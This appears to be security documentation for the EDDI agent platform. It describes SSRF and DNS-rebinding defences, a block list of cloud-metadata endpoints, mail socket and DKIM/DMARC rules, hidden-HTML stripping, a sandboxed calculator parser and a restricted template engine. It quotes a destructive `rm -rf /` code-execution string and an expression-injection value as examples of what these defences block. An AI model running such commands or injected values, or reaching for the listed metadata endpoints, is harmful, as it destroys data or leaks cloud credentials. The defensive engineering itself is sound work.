IPv6 addresses that carry an IPv4 address are unwrapped and the IPv4 address is re-checked against every IPv4 rule above: IPv4-mapped (`::ffff:x.x.x.x`), IPv4-compatible (`::x.x.x.x`), NAT64 well-known prefix (`64:ff9b::x.x.x.x`, RFC 6052), 6to4 (`2002:xxxx:xxxx::/48`, RFC 3056) and Teredo (`2001::/32`, server and client address). On a NAT64 network `64:ff9b::7f00:1` *is* 127.0.0.1 once the gateway translates it, so checking the IPv6 address alone let it through. The same unwrapping applies to the always-on cloud-metadata refusal.

### Cloud Metadata Endpoint Blocking

Cloud provider metadata services are explicitly blocked by IP and hostname:

- `169.254.169.254` (AWS, GCP, Azure metadata)
- `fd00:ec2::254` (AWS IPv6 metadata)
- `100.100.100.200` (Alibaba Cloud)
- `168.63.129.16` (Azure WireServer)
- `192.0.0.192` (Oracle Cloud)
- `metadata.google.internal`, `metadata.goog` (GCP)
- the whole link-local range (`169.254.0.0/16`, `fe80::/10`), including a hostname that resolves there

### Internal Hostname Blocking

Hostnames that indicate internal services are rejected:

- `localhost`
- Any hostname ending in `.local`
- Any hostname ending in `.internal`

### DNS rebinding

The checks above resolve the host; the HTTP client then resolves it **again** to connect, and none of the clients EDDI uses can be handed the validated addresses (the JDK `HttpClient` has no resolver hook, and an IP-literal URL would break TLS SNI and certificate checks). Both lookups normally read the JVM's positive DNS cache — 30 seconds by default, and Vert.x resolves through the JDK because `quarkus.vertx.use-async-dns` is off — so they agree. A rebinding name aims for the instant that cache entry expires between the two, answering with a public address for the check and a private one for the connection. What each path does about it:

| Path | Guard | What is left |
| --- | --- | --- |
| httpcalls (Vert.x client, `HttpClientModule`) | Before a byte of the request is written, the address the connection **actually reached** is checked — first request, pooled connection and every redirect hop alike. A metadata or link-local peer is refused always; with `eddi.security.ssrf-protection.enabled=true`, a loopback, private or internal peer is refused unless the request's host is on `eddi.security.ssrf-protection.allowed-hosts`. With protection off, a redirect hop may connect to a private or loopback peer only when the hop before it connected to that same class (or the host is allow-listed) — the "no step into a more private class" rule, applied to the connected peer as well as the name. | Nothing for the address check |
| `OutboundHttp` on the Vert.x engine (`eddi.http.outbound.<profile>.engine=vertx`; the `apicalls` profile's default, which nothing sends through yet) | As on the JDK engine below, **plus** the address the connection actually reached is checked before a byte of the request is written, on every hop and every pooled connection: a `STRICT` hop refuses a loopback, private, link-local or metadata peer, a `METADATA_ONLY` hop a metadata or link-local one (`ConnectedPeers`). The request fails and its connection is closed, which evicts it from the pool, so no later request is sent over it; a pooled connection is checked again by each request it is handed to. | Nothing for the address check — except through a forward proxy, whose connection's peer is the proxy; there only the post-exchange recheck applies |
| `OutboundHttp` (LLM tools, crawler, attachments, A2A, OpenAPI specs) | The hop's check runs a second time once the response headers are in. The connection's own lookup is the one the cache now holds, so a target that has turned private, or into the metadata service, is refused and its response discarded before it reaches the caller or a redirect. | The request itself was sent (a blind request, no response). An exchange slower than the cache lifetime, or `networkaddress.cache.ttl=0`, defeats the second look; EDDI logs a warning at startup when the cache is disabled. A pooled connection opened under a laxer policy for the same host is not re-checked |
| LLM providers and embedding models (langchain4j JDK client, `BoundedJdkHttpClient`) | Models are cached for as long as they are used, so the endpoint is validated when the model is built **and** again before every request the cached client sends (OpenAI, OpenAI-compatible presets, Ollama, Anthropic, Gemini, Mistral; OpenAI, Ollama, Gemini and Mistral embeddings; the Chroma vector store). | The same cache-expiry window as any pre-connect check. Providers built on their own SDK transport (Azure, Bedrock, Vertex, Oracle, Hugging Face; the other embedding providers) and the other vector stores (pgvector, Qdrant, Elasticsearch) are checked at build time only, and so is the `proxyHost` of a MongoDB store: the client looks the name up again when it connects. A MongoDB Atlas store's hosts are checked when the driver connects as well (next row). Its credential must be a user name and password (`SCRAM-SHA-1`, `SCRAM-SHA-256`, `PLAIN`): `MONGODB-OIDC`, `MONGODB-AWS`, `GSSAPI` and `MONGODB-X509` would authenticate with the EDDI host's own cloud, Kerberos or certificate identity to whatever server the string names, so they and any `authMechanismProperties` are refused. An existing knowledge base that uses one stops working until it uses a password, or until an administrator lists the mechanism in `eddi.rag.mongodb-atlas.allowed-auth-mechanisms` |
| A MongoDB vector store (`mongodb-atlas`, the MongoDB driver) | The driver does not look names up itself: EDDI is its address resolver. Each host — one written in the connection string, one an SRV record names, a replica-set member — is looked up **once**, every address of the answer is held to the policy for the port being dialled (an `allowed-hosts` entry written as `host:port` opens that port and no other), and the driver connects to exactly those addresses. | For these hosts nothing: there is no second lookup. The store's `proxyHost` is the exception: it is checked as a destination when the store is built, but the driver looks its name up again when it opens a connection, as the clients of pgvector, Qdrant and Elasticsearch do. The driver hands the proxy the names of the MongoDB hosts, and the proxy looks them up: EDDI checks the hosts written in the connection string once, with its own lookup, when the store is built, and does not see the addresses the proxy connects to, nor check the hosts an SRV record or a replica set names. **The proxy must enforce the destination policy itself**, as for the forward proxy in the next row. Write the proxy as an IP address, or use a name whose DNS you control. |
| Any path through the forward proxy (`eddi.http.outbound.proxy.*`) | None of the above can help: the proxy resolves the target name itself and connects wherever its own answer points, so EDDI's checks — and the post-exchange recheck, which looks up the target host itself — rest on a lookup the proxy need not share (split-horizon DNS, or a rebinding name answering the two resolvers differently). EDDI logs a `WARN` at startup when a proxy is configured while `eddi.security.ssrf-protection.enabled=true`. | Everything: **the proxy must enforce the egress deny list itself** — loopback, private, CGNAT (`100.64.0.0/10`), link-local, unique-local and the cloud metadata addresses listed above. Proxy routing is unchanged |
| MCP servers (langchain4j transport on `BoundedJdkHttpClient`, `McpToolProviderManager`) | The server URL is validated on every discovery, a cache hit included, and again by the transport's HTTP client before each request — handshake, `tools/list`, every tool call — is sent. The same client caps each response at `eddi.llm.max-response-bytes`, and a paginated listing at `eddi.mcp.list.max-pages` pages, `eddi.mcp.list.max-items` entries and `eddi.mcp.list.deadline-ms` (see [MCP Client](mcp-client.md#what-is-governed)). | The same cache-expiry window as any pre-connect check; the transport exposes no connected address to check after the fact |

Keep `networkaddress.cache.ttl` at its default or above 0: with the positive cache off every lookup is fresh and the two answers can differ at will.

### Usage

```java
import static ai.labs.eddi.modules.llm.tools.UrlValidationUtils.validateUrl;

// In any tool method that accepts a URL:
validateUrl(url); // throws IllegalArgumentException if blocked
```

---

## Mail Sockets — `SafeSocketConnector`

IMAP and SMTP are raw TCP, which the HTTP client's SSRF policy does not cover. A mail host that a channel or
knowledge-base author types in would otherwise be an internal port scanner ("does `10.0.0.5:993` answer?").
`SafeSocketConnector` (`engine/net`) is the only way EDDI opens such a socket, and it applies the same address rules
as `UrlValidationUtils` — it calls `isPrivateAddress` and `isBlockedHostname` rather than keeping a copy:

| Rule | Detail |
|---|---|
| Host is a DNS name | IP literals are refused in every spelling resolvers accept (`127.0.0.1`, `2130706433`, `0x7f.0.0.1`, `[::1]`), as are single-label names. A mail server has a name, and TLS validates that name |
| Internal names refused before lookup | `localhost`, `*.local`, `*.internal`, cloud metadata host names |
| Allowed ports only | IMAP `993` (TLS) or `143` (STARTTLS, required); SMTP `465` (TLS) or `587` (STARTTLS, required). No port 25, no plaintext session |
| Deployment allowlist | When `eddi.email.allowed-hosts` is set, the host must match an entry (`host` or `*.domain`; the wildcard does not match the domain itself). Empty allows any public host |
| Resolved once, every address checked | One DNS answer with a private, loopback, link-local, CGNAT, ULA, metadata, multicast or unspecified address — or an IPv6 form embedding one — refuses the host |
| Pinned | The socket connects to the first address of that one resolution. A mail library re-resolving the name (DNS rebinding) is ignored: the socket accepts only the vetted host and port and connects to the pinned address |
| TLS always verified | Certificate chain against the JVM trust store and host name against the certificate. There is no setting that turns either off |
| Timeouts | 10 s connect, 60 s per read |

The allowlist does **not** exempt private addresses: an on-premises mail server named by a channel or knowledge-base
author is refused.

The [email channel](email-integration.md) is such an author: its IMAP host — and in conversation mode its SMTP relay
(`smtpHost`, 587 with STARTTLS required or 465 with TLS) — is checked by this policy when the integration is saved and
again on every poll and every reply. A channel reply never goes through the operator policy or the system mailer: the
transport refuses any endpoint that is not an author-policy SMTP endpoint, and refuses outright for an integration
that is not in conversation mode. Its other guards — sender authentication before identity, the loop guard,
allow/blocklists, the claim that keeps a mail from running twice, mail rendered as template *data*, executables never
stored, unauthenticated senders without memory, the sender in the thread key (hijack guard) — are described in
[email-integration.md → Security](email-integration.md#security).

### Email replies (conversation mode)

| Threat | Guard |
|---|---|
| Backscatter to a forged `From` | `requireAuthentication` is forced on: an unauthenticated mail never reaches a turn. The reply decision (`EmailReplyRecipients`) also requires an authenticated email identity (never `email-anon:`) and the `aligned-pass` verdict on the answered mail's step, so a reply cannot be produced even for a turn that should not have run |
| The model choosing a recipient | No tool or output field names one. The `To` is the authenticated `From` of the answered mail (from the ledger, cross-checked with the step); the `Reply-To` only with `honorReplyTo` and exactly one address (warned at save). `Cc` only with `replyAudience: thread`: the answered mail's DKIM-signed `To`/`Cc` recipients matching `replyAllowedRecipients`, derived by one pure function, never widened on a retry, and only for a conversation that runs as the integration's memory-less `email-thread:` identity ([email-integration.md](email-integration.md#replying-to-the-thread)) |
| Thread hijack with a known Message-ID | A mail continues a conversation through EDDI's own Message-IDs only when its authenticated sender started it, or with `anyAuthenticatedParticipant` received a reply in it; everyone else gets their own conversation |
| Reply loops | `Auto-Submitted: auto-replied` on every reply, the inbound loop guard, and `maxRepliesPerThreadPerHour` counted from the ledger |
| Spoofed bounces suppressing someone | A delivery report counts only for a Message-ID this integration minted (random) and only for that reply's recipient |
| Header injection | Subject, display name and addresses are refused with a line break or control character by the renderer; `fromName` is refused at save |
| Template injection through the answer | `replyTemplate` is author text; the agent output and the subject are substituted as data by the restricted engine |
| Duplicate or lost replies | One ledger row per (conversation, step, kind) under a unique key; first attempt inline, retries with backoff, rebuild from the conversation after a crash; no body stored |

### The operator policy — the system mailer's relay

The rules above are the **author** policy (`resolve`). A host the deployment's **operator** set in
`application.properties` — today only the [system mailer](configuration-reference.md#email)'s
`eddi.mail.smtp.host` — goes through `resolveOperator` instead. The operator already controls the network the process
runs in, so the rules that stop an author probing it are lifted, and nothing an author or an agent writes can reach
this path:

| Rule | Author (`resolve`) | Operator (`resolveOperator`) |
|---|---|---|
| Private, loopback, CGNAT, ULA addresses | refused | allowed (an on-premises relay, a Postfix sidecar) |
| IP literals, single-label names (`localhost`, `relay`) | refused | allowed |
| Ports | 993/143, 465/587 | any (25 included) |
| `eddi.email.allowed-hosts` | applied | not consulted — it confines authors |
| Link-local and cloud-metadata addresses | refused | **refused** |
| Resolved once and pinned | yes | **yes** |
| TLS certificate and host name verified | always | **always**, when TLS is used |
| Plaintext session | never | only `eddi.mail.smtp.tls=none` with `eddi.mail.smtp.allow-plaintext=true`, and never with a credential |

`TlsMode.PLAINTEXT` cannot exist on an author endpoint: the `Endpoint` constructor refuses it. STARTTLS on the system
mailer is required, not opportunistic — a relay that does not offer it gets no message and no credential.

For Angus Mail, `angusProperties(endpoint)` installs the pinned factory for both plain and TLS connections, turns
`socketFactory.fallback` off (otherwise a refusal inside the factory makes Angus retry with an unguarded socket of
its own), requires STARTTLS where it is used, and keeps `ssl.checkserveridentity` on. Callers add only their
authentication settings, never `*.ssl.trust`, socket-factory, proxy or SOCKS properties.

The mail core it serves (`engine/mail`) treats every message as untrusted: size, header (the message's own block,
each MIME part's and all parts' together), nesting, part and attachment limits are enforced before the work they
bound, a parse that fails halfway refuses the message instead of reaching the caller as an unexpected error, executables never carry content,
archives are never expanded, HTML is converted with hidden content removed (`display:none`, `hidden`, zero opacity, zero-size or
transparent text, a mask of transparent gradients, also when a style rule sets that size or colour and nothing on the element or below it sets another,
elements scaled to nothing, a box whose `height`, `width`, `block-size` or `inline-size`, or maximum of these, is zero and that cuts off its text (any `overflow` but `visible`, `contain` with paint containment, or a `clip-path`; size containment without a height counts as zero, and a height in `%`, `em` or `calc()` is left out there; a table and its parts grow with their text, and only `overflow:hidden` counts for them), unless a `min-height` or `min-width` of more than 10px in `px` or another absolute unit makes room and no rule sets another one for the element (a minimum in `%`, `em`, `vw` or by the content does not count), text the colour of its background (set by inline styles, attributes or style rules; where a block that may not apply sets a colour, each colour the text
or its background can have counts, and more than 16 of them hide the text; the colours of style rules are read in mail mode only; `lab()`, `lch()`,
`oklab()`, `oklch()`, `hwb()`, `color()` in sRGB and Display P3, the light colours of the system such as `Canvas` and `WindowText`, `light-dark()`, and `var()` by every value the
message gives the variable and its fallback, also inside a colour function, are worked out; any other computed colour, such as `color-mix()` or `rgb(from …)`, can be any colour, so the text is hidden.
The values of a variable are collected for the whole message: where a class chooses between two themes, each value counts for every element that uses the variable. A `var()` can be any colour
when the message uses `@property`, writes a backslash in the name of a variable, sets it in two spellings that differ only in case, gives it more than 16 values, or leads to more than 16 combinations in one colour;
a translucent colour counts mixed with what is behind it, and `color`, `bgcolor` and the `text`, `link` and `vlink` of `<body>` are read by HTML's rules for legacy colours),
off-screen positioning (an offset together with the position in the same declaration block), comments, and `<style>` hiding rules, including those inside `@layer`, screen-wide `@media` blocks and `@supports` blocks, unless their condition is known not to hold (known are the short terms mail uses, answered as WebKit and Blink do on a desktop, so a block for iOS alone, such as one for `-webkit-touch-callout` or `-webkit-overflow-scrolling`, is ignored; in a block with any other condition, what hides counts and what shows does not), but not those behind a media
feature such as `(max-width:600px)`, where responsive mail hides its alternate copy; a rule whose selector cannot be judged, such as `:has()`,
or that stands in a nested rule, `@container` or `@scope`, applies to nothing, so that visible text is not lost; `display` follows the
cascade, so a stronger rule shows an element again, also one with the `hidden` attribute, but of two rules in different cascade layers the
hiding one counts; an animation never shows hidden text again, as many mail programs run none; limits of the size check: a flex
pane that starts at zero and grows (`flex:1;height:0;overflow:auto`) is left out, also in an uploaded page, a logical size of zero counts for both
sides, `overflow-clip-margin` is not read, nor is a mask that hides by its brightness (`luminance`) with opaque colours; over a
background picture or gradient that surely lies behind all of the text a text colour hides nothing: its size is `auto`, `cover`, 100% or more, or it repeats (an image set to `contain` has to repeat, a gradient fills the box);
its place is a keyword, 0 or a percentage from 0 to 100 on each axis on which it does not repeat; every colour of a gradient differs from the background and the text; and
a colour set along with an image, other than a gradient, counts, as it is what shows until the image is loaded; a background of more than 64 layers is not read, and hides the text; class names and ids are compared with regard to case, as a browser does but in quirks mode — `HiddenContentFilter` in
mail mode; web and file ingestion use its conservative page mode, which keeps
script-revealed content and drops only comments, 1px text, transparent text and explicitly same-coloured text),
a `multipart/alternative` whose plain and HTML parts say different things is flagged `ALTERNATIVES_DIVERGE`, and
the plain-text renderer refuses any header value containing a line break. Every one of these passes is linear in
the input — style blocks are read by a single forward scan, never by a backtracking regular expression, folded
headers are unfolded in one pass, Outlook's quoted header block is found by one scan for its labels, hidden elements
are removed together, matching style rules and reading backgrounds, gradients by their colour stops, is counted in steps with one limit for all HTML parts of a message (over it the message is
refused as `TOO_COMPLEX`, the same way on every machine; a page or file over the same limit fails with a reason), and a long address list is read in one pass with the entries the mail library finds in a short
one, up to 2,000 for `To`, 2,000 for `Cc` and 50 for `Reply-To` (each on its own, so one header cannot use up what
another needs); a message with more is flagged `ADDRESS_LIST_TRUNCATED`. Plain text is cut at
`eddi.email.max-plain-characters` (a million; all text parts together, flagged `TEXT_TRUNCATED`) before it is split
into lines or words, as the HTML is cut at `eddi.email.max-html-characters` before it is parsed. Addresses are
compared in lower case, in every script, and a letter outside ASCII never becomes an ASCII one. A file name is read as
mail programs read it: without the quotes it needs up to the next semicolon (`filename=My File.pdf`), and in quotes up
to the closing one, whatever follows. An executable is recognised by the ending of that name, by the declared type or
by the first bytes of its content. Two kinds of `Content-Type` must be well-formed all the same: a multipart type, and
one that makes the message itself an enclosed message. The signature check below reads them the same way.

---

## Mail Sender Authentication — DKIM and DMARC

A `From:` header is a string the sender types. Before the email channel (plan Phase 2) lets a mail reach an agent
under its sender's identity, EDDI checks the DKIM signatures on the **raw bytes** itself and then DMARC alignment —
provider verdicts are inconsistent, mostly unsigned, and absent for IMAP. One call, `SenderAuthenticator.authenticate`
(`engine/mail`), returns `MailAuthentication`: `ALIGNED_PASS`, `PASS_UNALIGNED`, `FAIL` or `NONE`, the signing domain,
a reason, a `temporary` flag and the outcome of every evaluated signature. **Only `ALIGNED_PASS` counts as
authenticated.**

| Rule | Detail |
|---|---|
| Algorithms | `rsa-sha256` (keys of 1024–8192 bits, public exponent at most 64 bits) and `ed25519-sha256` (RFC 8463, the JDK's EdDSA). `rsa-sha1` fails (RFC 8301), as does any other algorithm |
| Canonicalisation | `simple` and `relaxed` for header and body, in every combination (RFC 6376 §3.4). Bare-LF input (a message stored on Unix) is converted to CRLF first |
| `l=` refused | A body-length limit lets anyone append unsigned text to a signed mail and keep the signature valid; a signature carrying `l=` fails |
| Header selection | Bottom-up per RFC 6376 §5.4.2; a name listed in `h=` more often than the header occurs binds its absence (over-signing), so a header added later breaks the signature. A signature must cover `From` |
| One `From`, one mailbox | Exactly one `From` field with one mailbox, counted on the raw bytes as well as by the parser. A second `From` added above a once-signed one is not hashed — the signature still verifies — and many clients display it, so such a message is `FAIL` whatever its signatures say. The same holds for a duplicated `Subject`, `Date`, `Message-ID`, `In-Reply-To`, `References`, `Reply-To`, `Content-Type`, `Content-Transfer-Encoding` or `MIME-Version` |
| Body headers signed | No `Content-Type`, `Content-Transfer-Encoding` or `MIME-Version` may occur more often than the aligned signature's `h=` lists it. Without this, whoever holds someone's signed mail — a reply in which they had the victim quote a text carrying a MIME boundary and a part — could prepend `Content-Type: multipart/mixed; boundary=…`: the body hash and signature still verify, the mail library reads the topmost `Content-Type`, and EDDI would run the attacker's part as the victim's words. Gmail leaves `Content-Type` out of `h=`, so its one instance can be *replaced*. Then, by default, a `message/*` type refuses the pass and a `multipart/*` type passes only when the signed body's first non-blank line is exactly `--<its boundary>` (no preamble): a replacement with an attacker's boundary fails unless the signed body already begins with that delimiter, and one keeping the boundary only re-labels the signer's own parts. A single-part type is refused too when the signed body begins with a MIME delimiter, or holds a delimiter line directly followed by a `Content-` header line within its first 64 KB (a preamble before the first part): a genuine multipart relabelled `text/html` would be read as one part, its quoted text losing the line structure that marks it as quoted, and a quoted `@mention` would address and route the mail. `eddi.email.dkim.require-signed-content-headers=true` is the hardened rule (any unsigned `Content-Type`, or an unsigned non-identity transfer encoding, refuses the pass), for deployments whose senders all sign `Content-Type`, such as Microsoft 365 |
| Signature age | `eddi.email.dkim.max-signature-age` (default 7 days): at the delivery instant the signature's `t=` — or, without one, the `Date` it signs — may be no older. A signature with neither is not an aligned pass, nor is one whose signed Date (without `t=`) is more than an hour ahead of the delivery instant — a far-future Date would never grow too old. A mail whose Message-ID is unsigned or missing is deduplicated on its signature (the domain and the decoded `b=` bytes, so respelling `b=` does not change the key). Anyone can deliver a genuine signed mail to the mailbox again; this bounds how long a copy runs as its author. `0` disables it |
| Only signed headers steer | An aligned pass carries the headers its signature covers (every instance signed), and the email channel applies them (`InboundMail.signedView`): an unsigned `Subject` is no subject (no trigger-word routing, not shown to the agent), only the signed instances of `To`/`Cc` count (no plus-tag from an added `To`), an unsigned `Reply-To` is never a reply target. `In-Reply-To`, `References` and `Date` are read even unsigned — Gmail does not sign the thread headers, and a continuation already requires the authenticated sender to be the conversation's own, so a forged id can only put the mail into its sender's own earlier conversation. A mail whose `Message-ID` is unsigned is also deduplicated on its signature, so a copy under a new Message-ID is refused (`duplicate:replayed_signature`). The loop guard reads every header: those only ever refuse a mail |
| Residual | (1) A single-part signed mail from a signer that does not sign `Content-Type`, whose body begins at byte 0 with attacker-quoted text that is a MIME delimiter: the type can then be swapped to `multipart/*` with that boundary. (2) The charset or text subtype of a single unsigned non-multipart `Content-Type`, and an unsigned transfer encoding by default, can be changed — the signed bytes are re-decoded, no part is added. (3) The integration's own address need not appear in the signed `To`/`Cc` (distribution lists, aliases and BCC deliver without it); the signature age and the digest dedup bound a replay instead |
| Key record | `v=DKIM1` (first, if present), `k=` matching the algorithm, `h=` allowing sha256, `s=` allowing email, one record per selector. Empty `p=` = revoked = `FAIL`. `t=y` (testing) is not a pass: a message with only such signatures is `NONE`. `t=s` requires `i=` to equal `d=` |
| Identity and time | `i=` must lie within `d=`. An expired `x=`, an `x=` before `t=`, or a `t=` more than 5 minutes in the future fails. Both are judged at the delivery instant when the transport passes the receiving server's own timestamp (IMAP `INTERNALDATE`, never a sender header), clamped to `[now − eddi.email.dkim.max-delivery-age, now]` (default 7 days); otherwise at the current time |
| DMARC alignment | The `From` domain and a passing signature's `d=` must share an organisational domain (relaxed), or be equal when the `_dmarc` record says `adkim=s` (strict). The record is read from the `From` domain, else from its organisational domain (RFC 7489 §6.6.3); none = relaxed. A DMARC lookup that fails temporarily assumes strict and sets `temporary`. Alignment is judged **before** any key lookup: signatures whose `d=` could align (relaxed) are verified first; once one passes, the rest are `SKIPPED` without a lookup. Others are still verified (`PASS_UNALIGNED` stays a verdict), but a temporary failure of a signature that can never align never makes the result `temporary` — an attacker's key server that times out cannot defer a mail for a day |
| Public Suffix List | Organisational domains come from the bundled Public Suffix List (ICANN and private sections, wildcard and exception rules), never fetched at runtime — see below |
| DNS | TXT lookups through dnsjava (`MailDnsResolver`): `eddi.email.dns.servers` or the system's resolvers, a timeout, a cache that honours each record's TTL capped at `eddi.email.dns.cache-max-ttl` and bounded in size (a temporary failure is cached for two minutes), at most `eddi.email.dns.max-lookups-per-message` network lookups per message, records over 4096 characters or answers of more than 10 records refused. DNSSEC is not required: run a validating resolver to add it |
| Bounds | At most 5 signatures evaluated (the rest are counted), a 256 KB header block, 100 names per `h=`, one body hash per canonicalisation however many signatures there are, and the body is checked before the key is fetched so a tampered mail spends no lookup. Never throws: broken or hostile input is `FAIL` or `NONE` with a reason |
| Provider fallback | `SignedProviderVerdict`, for a transport that receives a provider verdict under a signature it verified (Amazon SES over SNS). Used only when the local check could not run (no raw bytes, or every key lookup failed temporarily); never in place of a local `FAIL`, `NONE` or pass, and alignment is still EDDI's own. No provider implements it yet |

**What an aligned pass proves, and what it does not.**

- It authenticates the **domain**, not the person: anyone who can send through `example.com`'s signing servers can
  write as `ceo@example.com`. Treat it as "this came from that organisation's mail system".
- **SPF is not evaluated.** EDDI never sees the IP address that delivered the mail, so DMARC can only be satisfied by
  aligned DKIM here. A domain that publishes SPF but does not sign with DKIM is never authenticated (most large
  senders sign).
- **Forwarded and mailing-list mail** usually breaks or replaces the original signature: a list that rewrites the
  subject or adds a footer gives `FAIL`, one that re-signs as itself gives `PASS_UNALIGNED`. **ARC is not
  evaluated**, so such mail is not authenticated.
- It does not say **whom the mail was written to**: a signed mail stays valid wherever it is delivered. An email
  integration gives a mail whose signed `To`/`Cc` does not name it no extra rights of a sender role, and
  `requireSignedRecipient` refuses it ([Mail written to somebody else](email-integration.md#mail-written-to-somebody-else)).
- `temporary=true` means a DNS failure or the lookup budget prevented a check; trying the same message again later
  may authenticate it.

**The Public Suffix List** is `src/main/resources/mail/public_suffix_list.dat`, the Public Suffix List project's file
taken unmodified (MPL-2.0, `licenses/MPL-2.0.txt`). `public_suffix_list.properties` next to it records the upstream
commit (currently `8437e526`, 2026-10-22) and the file's SHA-256; `PublicSuffixListTest` fails if the two disagree or
the file is missing. Refresh both with `python scripts/update-public-suffix-list.py` (latest upstream commit, or one
given as an argument) and review the diff: a newly listed suffix changes which domains align.

**dnsjava and the JVM resolver.** The dnsjava jar registers a `java.net.spi.InetAddressResolverProvider`, which the
JDK would use for *all* host-name resolution — including `SafeSocketConnector`'s and the SSRF checks'. Its provider
returns the JDK's own resolver unless the system property `org.dnsjava.spi.enable=true` is set. Never set it.

---

## Sandboxed Math Evaluation — `SafeMathParser`

**Applies to:** Calculator tool.

### Problem

The original implementation used Java's `ScriptEngine` (Nashorn/Rhino) to evaluate math expressions. A malicious expression could execute arbitrary JavaScript:

```
// DANGEROUS — would execute arbitrary code in old implementation:
java.lang.Runtime.getRuntime().exec('rm -rf /')
```

### Solution

The Calculator tool now uses `SafeMathParser`, a **recursive-descent parser** written in pure Java. It:

- Recognises only numeric literals, arithmetic operators (`+`, `-`, `*`, `/`, `%`, `^`), and parentheses
- Supports a fixed allowlist of math functions (`sqrt`, `pow`, `abs`, `sin`, `cos`, `log`, `exp`, etc.)
- Supports only two constants (`PI`, `E`)
- Has **no code execution capability** — unrecognised tokens cause an immediate parse error
- Requires no external dependencies (no Rhino/Nashorn/GraalJS)

### Allowed Grammar

```
expression → term (('+' | '-') term)*
term       → power (('*' | '/' | '%') power)*
power      → unary ('^' unary)*
unary      → ('-' | '+')? primary
primary    → NUMBER | FUNCTION '(' args ')' | '(' expression ')' | CONSTANT
```

### Supported Functions

`sqrt`, `pow`, `abs`, `ceil`, `floor`, `round`, `sin`, `cos`, `tan`, `asin`, `acos`, `atan`, `atan2`, `log`, `log10`, `exp`, `signum`/`sign`, `toRadians`, `toDegrees`, `cbrt`, `min`, `max`

---

## Runtime Template Engine

**Applies to:** every Qute template EDDI renders at runtime — system prompts, output texts and quick replies, httpcall URLs/headers/bodies, property instructions, MCP tool arguments, group-discussion prompts, the approver-facing `approvalContext` blocks of [HITL](hitl-approval-context.md) and the template preview endpoint.

### Templates are author text; data is never a template

A template string comes from agent configuration. Everything that reaches a template at render time — the user's message, conversation properties, context, API and MCP responses, model output — is **data**: it is substituted into the template and written out literally, whatever braces it contains. EDDI keeps that boundary in three places where it used to be crossed:

- **Property instructions.** A value read through `fromObjectPath` (in `property.json`, and in the `postResponse.propertyInstructions` of httpcalls, LLM and MCP tasks) is stored exactly as found. Only `valueString` and the property `name` are rendered as templates. A configuration that relied on a navigated value being rendered a second time no longer gets that; write the template in `valueString` instead.
- **Output supplied as data.** Output and quick replies sent as `context` on a turn, and those a `postResponse` builds (`outputBuildInstructions`, `qrBuildInstructions` — rendered once, the author's `outputValue` with the response substituted), are stored verbatim (`IData#isVerbatim`, persisted with the step so it survives a HITL resume). The templating task (`eddi://ai.labs.templating`) leaves them alone and marks everything it renders verbatim, so a second templating pass cannot re-evaluate substituted values; output authored in an output configuration is rendered once, as before.
- **Generated agents.** The system prompt a model chooses for a sub-agent (`create_sub_agent`) is stored inside a Qute unparsed block, so the new agent receives exactly the text the model wrote. Parameter names from an OpenAPI specification (MCP API tools, the setup wizard) are reduced to plain identifiers (`[A-Za-z_][A-Za-z0-9_]*`, e.g. `pet-id` → `pet_id`) before they become `{...}` placeholders.

### A restricted engine

Runtime templates are **not** rendered by the Qute engine Quarkus injects — that engine is built for an application's own, build-time-checked templates. `RuntimeTemplateEngineFactory` builds a separate engine from it, through allow-lists:

| Feature | Runtime templates |
|---|---|
| Namespaces | `vault`, `eddivault`, `connection`, `vars`, `caller` (pass-through references), `uuidUtils`, `json`, `encoder` (EDDI extensions), `str`, `time` (Qute helpers). **`config:`, `inject:` and `cdi:` resolve to nothing**, so they cannot read configuration, environment variables or beans |
| Sections | `{#if}`, `{#for}`/`{#each}`, `{#let}`/`{#set}`, `{#with}`, `{#when}`/`{#switch}`. No `{#include}`, `{#insert}`, `{#eval}`, `{#fragment}`, `{#cache}` or user tags; `str:eval` is removed |
| Object access | Maps, lists and EDDI's string methods as before. On other objects only properties are read — record components, public no-argument getters (`getX`/`isX`/`hasX`) and public fields. Methods with arguments and non-getter methods are never invoked, and reflection-sensitive types (`Class`, class loaders, threads, `java.lang.reflect`, …) are never reachable |
| Missing values | Always render as an empty string (never `NOT_FOUND`), independent of `quarkus.qute.property-not-found-strategy` |

### Data in expression notation

A quick reply's `expressions` field is a template whose result becomes a trusted dictionary phrase on the next turn, parsed as expression notation (`choose(pizza), intent(order)`). Data substituted into it could otherwise write notation of its own: an item named `x), intent(admin` closed the author's expression and added `intent(admin)`, and an item named `*` became the wildcard, which equals every expression. This field is therefore rendered by a second engine (`ITemplatingEngine.processExpressionsTemplate`) — the same engine with the same restrictions and limits as above, built by the same code — plus one result mapper that applies to every value an expression **emits**:

- `(`, `)` and `,` are removed — the only characters the expression parser gives a meaning to;
- a value that the parser would read as `*` — the star with any whitespace the parser skips around it, including the Unicode spaces such as U+3000 and control characters — becomes empty. A star next to any other character (`5*3`) is kept: it is not the wildcard. U+00A0, U+2007, U+202F and the zero-width characters are not whitespace to the parser, so ` *` is kept and never matches as a wildcard either.

The mapper runs on emitted values only: conditions, loops, filters and comparisons see the data as it is, and the template's own text is kept — including text inside `{#if}` sections. A value an **operator** returns is a value, not template text, even when the author wrote it as a literal: `{x ?: 'intent(help)'}`, `{x.or('a,b')}`, `{flag ? 'a,b' : 'c'}`, `{#let v='a,b'}{v}{/let}` and `{str:fmt('%s,%s', a, b)}` emit `intenthelp` / `ab`. Only a bare literal expression (`{'a,b'}`) is kept. Write conditional notation as section text: `{#if flag}intent(help){#else}choose({item}){/if}`. Every other value is stripped where it is emitted: lists and maps render as `[a b]` / `{k=v}` without their commas, a decimal renders in plain digits where its magnitude is between `1e-7` and `1e21` (`12500000.5`, not `1.25E7`) and keeps Java's scientific notation outside that range (`1e-8` renders as `1.0E-8`, so a rule written `0.00000001` does not match it), a formatted number loses its grouping commas (data `1,500` gives `choose(1500)`), and a value with a comma or parentheses no longer equals a rule written with the raw value (`Smith, John` gives `choose(Smith John)`; write the rule for that).

The engine is used for output-set quick replies (`OutputTemplateTask`), quick replies a `postResponse` builds (`PrePostUtils`) and the LLM fallback quick replies (`LlmFallbackHandler`). The quick reply's `value`, which the user sees and types, is rendered by the ordinary engine and keeps the data as it is. A quick reply whose `expressions` are blank or absent (including one this mapper emptied) gets its expression generated from that `value` on the next turn; a value that would generate the wildcard `*` generates no expression at all (`InputParserTask.generateExpression`). The first time a template's value is changed by the mapper, a WARN names the expression (never the value). A `postResponse` with a `templateFilterExpression` renders the value and the expressions in two passes, but the filter is evaluated by the first pass only and replayed by the second, so each quick reply's value and expressions come from the same element even for a filter that is not deterministic.

### Render limits

| Property | Default | Bounds |
|---|---|---|
